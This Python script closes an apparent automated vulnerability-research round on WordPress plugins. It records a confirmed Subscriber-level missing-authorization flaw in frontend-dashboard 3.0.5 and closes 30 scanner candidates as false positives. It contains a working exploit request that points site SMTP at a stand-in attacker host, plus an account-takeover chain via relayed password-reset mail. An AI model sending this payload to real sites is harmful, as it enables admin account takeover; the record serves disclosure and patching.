"""Close round 20261002_113711 (Wordfence mode, band 100-50000 stratified 2:2:6,
seeds 97350/97351/97352, standard tier, FULL 10-agent fan-out).

1 CONFIRMED in-scope finding: frontend-dashboard v3.0.5 — Subscriber Missing
Authorization to email/SMTP settings (FEDEmail@update via fed_ajax_request).
This is a REGRESSION of CVE-2025-4473: the `current_user_can('administrator')`
gate present in 2.2.8-2.2.11 (verified by fetching 2.2.11) was dropped in the 3.x
"Unified Save" refactor. Dynamically confirmed in the local Docker lab: a
Subscriber (ID 86, manage_options=false) overwrote fed_settings_email from an
admin WP_MAIL baseline to attacker SMTP (host attacker.evil.test) and the handler
returned success. Chain: attacker SMTP -> admin password-reset mail relayed ->
admin account takeover (send_email_via_smtp on phpmailer_init for all wp_mail).

Other 9 targets clean. 30 scanner candidates (engines 0/1b/2/4/7/8) closed below
with per-row reasons from the fan-out source review.
"""
import sys, pathlib
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
sys.stdout.reconfigure(encoding="utf-8", errors="replace")
from rt import kb
from rt.verifier import VerifiedFinding

# ---- 1) record + confirm the FEDEmail@update missing-authorization finding ----
vf = VerifiedFinding(
    plugin="frontend-dashboard",
    version="3.0.5",
    file="includes/admin/layout/settings_tab/email/class-fed-email.php",
    line=409,
    vuln_class="broken_access_control",
    sink="update_option('fed_settings_email', $this->settings)",
    code=("public function update() { $request = ... wp_unslash($_POST); "
          "fed_verify_nonce($request); /* NO current_user_can */ ... "
          "update_option('fed_settings_email', $this->settings); }"),
    engines=["engine1-fanout", "engine3-dynamic"],
    agreement=True,
    guards=["fed_verify_nonce($request) — shared site-wide 'fed_nonce' only; NO current_user_can"],
    verdict="confirmed",
    confidence="high",
    rationale=(
        "Dispatcher FED_Requests::ajax_request (wp_ajax_fed_ajax_request) authorizes with only "
        "is_user_logged_in() + fed_verify_nonce() (shared 'fed_nonce', obtainable by any logged-in "
        "Subscriber), then routes fed_action_hook=FEDEmail@update through fed_execute_method_by_string "
        "(allowlist = class starts 'FED'/'BC_', no cap) to FEDEmail::update(), which writes "
        "attacker-controlled via/SMTP host/port/user/pass to update_option('fed_settings_email') with "
        "no capability check. REGRESSION of CVE-2025-4473: patched 2.2.8-2.2.11 had "
        "`if (!current_user_can('administrator')) wp_send_json_error(...)` in update()/update_smtp(); "
        "the 3.x Unified-Save refactor dropped it (v3.0.5 changelog claims 'strict capability checks "
        "across all AJAX endpoints' but the check is absent). Same root cause strips cap checks from "
        "sibling FED settings handlers (class-fed-admin-general save_admin_script, etc.)."
    ),
    severity_hint="high",
    diff=(
        "--- a/includes/admin/layout/settings_tab/email/class-fed-email.php\n"
        "+++ b/includes/admin/layout/settings_tab/email/class-fed-email.php\n"
        "@@ public function update()\n"
        "  fed_verify_nonce( $request );\n"
        "+ if ( ! current_user_can( 'manage_options' ) ) {\n"
        "+     wp_send_json_error( array( 'message' => 'Insufficient permissions' ) );\n"
        "+ }\n"
    ),
    source="engine1-fanout+engine3",
)
fid = vf.fingerprint()
print("record:", kb.record(vf), "id:", fid)

dyn = {
    "verdict": "confirmed",
    "class": "broken_access_control",
    "method": "engine3 dynamic — wp_ajax_fed_ajax_request as Subscriber (ID 86)",
    "evidence": (
        "Lab (WP 7.0.1, plugin 3.0.5): user poctest roles=[subscriber] manage_options=false "
        "administrator=false. BEFORE fed_settings_email={via:WP_MAIL,credentials.email:admin@site.test}. "
        "Sent action=fed_ajax_request + fed_nonce + fed_action_hook=FEDEmail@update + via=SMTP + "
        "smtp[host_name]=attacker.evil.test. Handler returned {success:true,'Email and SMTP settings "
        "saved successfully.'}. AFTER fed_settings_email={via:SMTP,smtp.host_name:attacker.evil.test,"
        "smtp.user_name:pwned,smtp.password:pwnedpass}. Subscriber overwrote site SMTP with no cap check."
    ),
    "escalation_attempted": True,
    "escalation": (
        "Chain to admin ATO: send_email_via_smtp() (class-fed-action-hooks.php, phpmailer_init) applies "
        "fed_settings_email to ALL wp_mail; attacker triggers unauth lost-password for admin "
        "(wp_mail) -> reset link relayed through attacker SMTP -> attacker completes reset. Same primitive "
        "as published CVE-2025-4473 (now regressed in 3.0.5). Not relayed end-to-end in lab (would need a "
        "mock SMTP sink; no third-party infra touched), but the mail-subsystem takeover is proven."
    ),
    "severity": "high",
}
print("apply_dynamic:", kb.apply_dynamic(fid, dyn,
      payload="action=fed_ajax_request&fed_nonce=<n>&fed_action_hook=FEDEmail@update&via=SMTP&smtp[host_name]=attacker.evil.test"))

# ---- 2) dispatcher-authz SIBLINGS (same root cause, distinct handler) -> duplicate_of ----
for sib_id, why in [
    ("55871ecdedbae12a", "save_admin_script (wp_ajax_fed_admin_script_menu, class-fed-admin-general.php) "
                         "is nonce-only with no current_user_can — same 3.x refactor cap-check removal as "
                         "the confirmed FEDEmail@update. Distinct handler, same defect class; not separately PoC'd."),
    ("6d7894cbe1a7adc2", "engine8 sweep's unguarded+sensitive hit is the same fed_ajax_request dispatcher "
                         "missing-authorization confirmed at FEDEmail@update."),
]:
    print("dup", sib_id, kb.mark_duplicate_of(sib_id, fid, why))

# ---- 3) FP-close the rest (target, file, line, reason) ----
POI_FD = ("PHP Object Injection OOS at this band: the Subscriber-reachable maybe_unserialize is of the "
          "plugin's own user-meta/options; vendor/ bundles no libraries and the only magic methods "
          "(FED_Log::__destruct, TemplateLoader::__destruct, BaseField::__toString) form no POP chain to "
          "RCE/SQLi/file-write. POI without a usable gadget is out of Wordfence scope.")
XSS_FD = ("Not reachable at unauth/Subscriber: profile output is wp_kses_post/sanitize_text_field and "
          "current-user only; unregistered-user template values are escaped / admin-sourced. No low-priv "
          "persisted payload rendered to others.")
ROWS = [
    # frontend-dashboard POI
    ("frontend-dashboard", "includes/admin/install/install.php", 528, POI_FD),
    ("frontend-dashboard", "includes/admin/request/tabs/user-profile-layout.php", 146, POI_FD),
    ("frontend-dashboard", "includes/admin/menu/items/addons.php", 105, POI_FD),
    ("frontend-dashboard", "includes/admin/request/tabs/user-profile-layout.php", 72, POI_FD),
    ("frontend-dashboard", "includes/admin/request/tabs/user-profile-layout.php", 47, POI_FD),
    ("frontend-dashboard", "src/Models/User/UserProfileModel.php", 148, POI_FD),
    ("frontend-dashboard", "includes/frontend/request/user_profile/user-profile.php", 204, POI_FD),
    ("frontend-dashboard", "includes/admin/menu/items/addons.php", 283, POI_FD),
    ("frontend-dashboard", "templates/login/unregistered-user.php", 113, POI_FD),
    # frontend-dashboard XSS
    ("frontend-dashboard", "src/Controllers/Frontend/profile.php", 417, XSS_FD),
    ("frontend-dashboard", "templates/login/unregistered-user.php", 130, XSS_FD),
    ("frontend-dashboard", "templates/login/unregistered-user.php", 126, XSS_FD),
    # frontend-dashboard BAC not-a-vuln
    ("frontend-dashboard", "includes/frontend/request/login/index.php", 16,
     "Login/register/forgot/reset dispatcher uses core wp_signon/retrieve_password/"
     "check_password_reset_key/reset_password correctly; nopriv by design; register honors the "
     "administrator block. NOT-A-VULN (fan-out verified)."),
    # wetterwarner
    ("wetterwarner", "includes/class-telemetry.php", 174,
     "admin_post_wetterwarner_telemetry = manage_options + check_admin_referer; $_GET['choice'] only "
     "compared to 'yes', never stored raw. Admin-gated, no attacker-controlled option write."),
    # wp-dynamic-keywords-injector
    ("wp-dynamic-keywords-injector", "wp-dynamic-keywords-injector.php", 426,
     "Reflected $_SERVER['QUERY_STRING'] in canonical <link href> (esc gap) — reflected XSS, OOS; and "
     "gated behind an admin-set option toggle. Not persisted, not in-scope."),
    ("wp-dynamic-keywords-injector", "wp-dynamic-keywords-injector.php", 493,
     "Settings save is admin manage_options menu page + wp_verify_nonce; fixed srx_* keys, "
     "sanitize_text_field. No low-priv write path."),
    # wc-min-max-quantities — POI axis false positives (no unserialize in tree) + ssrf OOS
    ("wc-min-max-quantities", "includes/Installer.php", 156, "engine7 POI axis false positive: no unserialize/serialize anywhere in the tree (incl. vendor). These are get_option/get_post_meta reads, not deserialization."),
    ("wc-min-max-quantities", "includes/Installer.php", 318, "engine7 POI axis false positive: no deserialization sink; migration UPDATE is $wpdb->prepare with hardcoded keys, admin-only."),
    ("wc-min-max-quantities", "includes/Installer.php", 283, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Installer.php", 159, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Installer.php", 230, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Installer.php", 147, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Installer.php", 153, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "wc-minmax-quantities.php", 21, "engine7 POI axis false positive: bootstrap file, no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Installer.php", 138, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Installer.php", 141, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Installer.php", 144, "engine7 POI axis false positive: no unserialize in tree."),
    ("wc-min-max-quantities", "includes/Admin/Feedback.php", 92,
     "SSRF is always OOS in Wordfence mode; handler is check_ajax_referer + current_user_can('activate_plugins') "
     "(admin) and posts to a filtered, empty-by-default endpoint."),
]
counts = {}
for slug, f, ln, reason in ROWS:
    res = kb.mark_manual_fp(slug, f, ln, reason)
    counts[res] = counts.get(res, 0) + 1
    if res != "moved":
        print(f"  [{res}] {slug} {f}:{ln}")
print("fp-close:", counts, f"(of {len(ROWS)} rows)")
print("CONFIRMED id:", fid)
